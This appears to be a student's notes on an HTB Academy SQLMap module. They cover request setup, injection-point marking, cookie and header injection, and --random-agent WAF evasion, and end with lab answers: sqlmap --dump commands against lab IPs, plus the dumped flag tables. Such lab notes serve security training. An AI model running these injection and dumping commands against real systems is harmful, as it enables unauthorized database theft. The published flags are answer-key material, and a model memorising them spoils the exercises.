# Running SQLMap on an HTTP Request

> HTB Academy – CPTS path | Module: SQLMap Essentials | Section: Running SQLMap on an HTTP Request

## 1. Why Request Setup Matters

- SQLMap has many options/switches for setting up the HTTP request **before** scanning
- Common mistakes that break detection:
  - Forgetting proper **cookie values**
  - **Over-complicating** the command line
  - Improperly formatted **POST data**

## 2. Copy as cURL (Fastest Setup)

- Use **Copy as cURL** from the **Network panel** in Chrome / Edge / Firefox DevTools
- Paste it into the terminal, then just **replace `curl` with `sqlmap`**

```bash
sqlmap 'http://www.example.com/?id=1' -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:80.0) Gecko/20100101 Firefox/80.0' -H 'Accept: image/webp,*/*' -H 'Accept-Language: en-US,en;q=0.5' --compressed -H 'Connection: keep-alive' -H 'DNT: 1'
```

- SQLMap needs either:
  - A **testable parameter value** in the request, or
  - An **auto-discovery switch**: `--crawl`, `--forms`, or `-g`

## 3. GET / POST Requests

### GET (via `-u`/`--url`)

```bash
sqlmap -u "http://www.example.com/?id=1"
```

### POST (via `--data`)

```bash
sqlmap 'http://www.example.com/' --data 'uid=1&name=test'
```

- Both `uid` and `name` get tested for SQLi

### Narrowing down which parameter to test

| Method | Example | Effect |
|---|---|---|
| `-p` | `-p uid` | Test **only** the named parameter |
| `*` marker | `--data 'uid=1*&name=test'` | Mark the **exact spot** to inject |

```bash
# Test only 'uid'
sqlmap 'http://www.example.com/' --data 'uid=1&name=test' -p uid

# Mark injection point manually
sqlmap 'http://www.example.com/' --data 'uid=1*&name=test'
```

## 4. Full HTTP Requests (`-r`)

Use `-r` when the request is **complex**: many headers, a long POST body, etc.

### Getting the request file

1. Capture the request in **Burp Suite** → right-click → **Copy to file**, or copy manually
2. Or from the **browser DevTools**: Network panel → right-click → **Copy > Copy Request Headers** → paste into a file

### Example request file (`req.txt`)

```http
GET /?id=1 HTTP/1.1
Host: www.example.com
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:80.0) Gecko/20100101 Firefox/80.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: close
Upgrade-Insecure-Requests: 1
DNT: 1
If-Modified-Since: Thu, 17 Oct 2019 07:18:26 GMT
If-None-Match: "3147526947"
Cache-Control: max-age=0
```

### Running it

```bash
sqlmap -r req.txt
```

> 💡 **Tip:** Just like `--data`, you can mark the injection point manually inside the request file with `*`, e.g. `/?id=*`

## 5. Custom Requests — Headers, Cookies, User-Agent

### Setting a cookie — two equivalent ways

```bash
sqlmap ... --cookie='PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'
sqlmap ... -H='Cookie:PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'
```

Same idea applies to:

| Option | Purpose |
|---|---|
| `--host` | Set the `Host` header |
| `--referer` | Set the `Referer` header |
| `-A / --user-agent` | Set the `User-Agent` header |

### Evading User-Agent-based blocking

| Switch | Effect |
|---|---|
| `--random-agent` | Picks a **random real browser** User-Agent from SQLMap's database |
| `--mobile` | Imitates a **smartphone** User-Agent |

> ⚠️ Default SQLMap User-Agent (`sqlmap/1.4.9.12#dev (http://sqlmap.org)`) is often **blocked by WAFs/protections**, so use `--random-agent` to blend in.

### Testing headers for SQLi (not just parameters)

- By default, SQLMap targets **HTTP parameters** only
- To test a **header** value, add the `*` marker after it:

```bash
sqlmap ... --cookie="id=1*"
```

- The same `*` marking principle works on **any part of the request**

### Custom HTTP method

```bash
sqlmap -u www.target.com --data='id=1' --method PUT
```

## 6. Custom Request Body Formats (JSON / XML)

- SQLMap also supports **JSON** (`{"id":1}`) and **XML** (`<element><id>1</id></element>`) POST bodies
- Support is "**relaxed**" — no strict constraints on how values are stored
- **Simple/short body** → `--data` is enough
- **Complex/long body** → use `-r` with a saved request file

### Example: JSON request file

```bash
cat req.txt
```
```http
HTTP / HTTP/1.0
Host: www.example.com

{
  "data": [{
    "type": "articles",
    "id": "1",
    "attributes": {
      "title": "Example JSON",
      "body": "Just an example",
      "created": "2020-05-22T14:56:29.000Z",
      "updated": "2020-05-22T14:56:28.000Z"
    },
    "relationships": {
      "author": {
        "data": {"id": "42", "type": "user"}
      }
    }
  }]
}
```

### Running it

```bash
sqlmap -r req.txt
```

**Output walkthrough:**

```
JSON data found in HTTP body. Do you want to process it? [Y/n/q]
[INFO] testing connection to the target URL
[INFO] testing if the target URL content is stable
[INFO] testing if HTTP parameter 'JSON type' is dynamic
[WARNING] HTTP parameter 'JSON type' does not appear to be dynamic
[WARNING] heuristic (basic) test shows that HTTP parameter 'JSON type' might not be injectable
```

- SQLMap **auto-detects JSON** and asks to process it
- `'JSON type'` here = the **value didn't change** the response → **not dynamic** → likely **not injectable** (in this example; just illustrates the process)

## 7. Key Takeaways

- **Copy as cURL** from DevTools is the fastest way to get a working SQLMap command
- Use **`-u`** for simple GET, **`--data`** for simple POST
- Use **`-r`** for anything complex: many headers, cookies, JSON/XML bodies
- Mark the **exact injection point** with `*` when SQLMap might guess wrong
- Use **`-p`** to restrict testing to one known parameter
- **`--random-agent`** / **`--mobile`** help avoid WAFs blocking SQLMap's default signature
- Headers (cookies, etc.) can be tested for SQLi too, with the same `*` marker
- SQLMap understands **JSON and XML** POST bodies natively

## 8. Command Cheat Sheet

```bash
# Basic GET
sqlmap -u "http://www.example.com/?id=1"

# POST data, test all params
sqlmap -u "http://www.example.com/" --data 'uid=1&name=test'

# POST data, test only one param
sqlmap -u "http://www.example.com/" --data 'uid=1&name=test' -p uid

# Mark exact injection point
sqlmap -u "http://www.example.com/" --data 'uid=1*&name=test'

# From a saved request file
sqlmap -r req.txt

# With a cookie
sqlmap -u "<URL>" --cookie='PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'

# Same, via header
sqlmap -u "<URL>" -H='Cookie:PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'

# Random User-Agent (WAF evasion)
sqlmap -u "<URL>" --random-agent

# Mobile User-Agent
sqlmap -u "<URL>" --mobile

# Inject via a header instead of a parameter
sqlmap -u "<URL>" --cookie="id=1*"

# Custom HTTP method
sqlmap -u "www.target.com" --data='id=1' --method PUT
```

## 9. To Revisit / Practice

- [ ] Capture a real request with Burp and run it through `sqlmap -r`
- [ ] Try `--data` with the `*` marker vs `-p` and compare behaviour
- [ ] Test `--random-agent` and `--mobile` against a target with basic WAF rules
- [ ] Craft a request with a JSON body and mark a field for injection, e.g. `{"id":1*}`
- [ ] Practice injecting into a **cookie** or **header** instead of a URL parameter
- [ ] Compare `--method PUT` vs default GET/POST on the same vulnerable endpoint
- [ ] Note: find out exactly how SQLMap decides a JSON/XML field "appears dynamic" or not

Question 1
What's the contents of table flag2? (Case #2)
> sqlmap 'http://154.57.164.73:36216/case2.php' --data 'id=1'  --batch --dump
HTB{700_much_c0n6r475_0n_p057_r3qu357}

Question 2
What's the contents of table flag3? (Case #3)

in the broswer copy the request as copy as curl. Change the curl to sqlmap
> sqlmap 'http://154.57.164.78:37323/case3.php' \
  --compressed \
  -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8' \
  -H 'Accept-Language: en-US,en;q=0.9' \
  -H 'Cookie: id=1*' \
  --level=2 \
  --batch --dump

Database: testdb
Table: flag3
[1 entry]
+----+------------------------------------------+
| id | content                                  |
+----+------------------------------------------+
| 1  | HTB{c00k13_m0n573r_15_7h1nk1n6_0f_6r475} |
+----+------------------------------------------+

Question 3
What's the contents of table flag4? (Case #4)
catch the request on  burp suite and copy and paste it to 'case4.txt' by "> nano case4.txt"
> sqlmap -r case4.txt --time-sec=10 --batch
> sqlmap -r case4.txt --time-sec=10 --batch --dump # to dump every table

>  sqlmap -r case4.txt --time-sec=10 --batch --dump -D testdb -T flag4 #To be specific

Database: testdb
Table: flag4
[1 entry]
+----+---------------------------------+
| id | content                         |
+----+---------------------------------+
| 1  | HTB{j450n_v00rh335_53nd5_6r475} |
+----+---------------------------------+
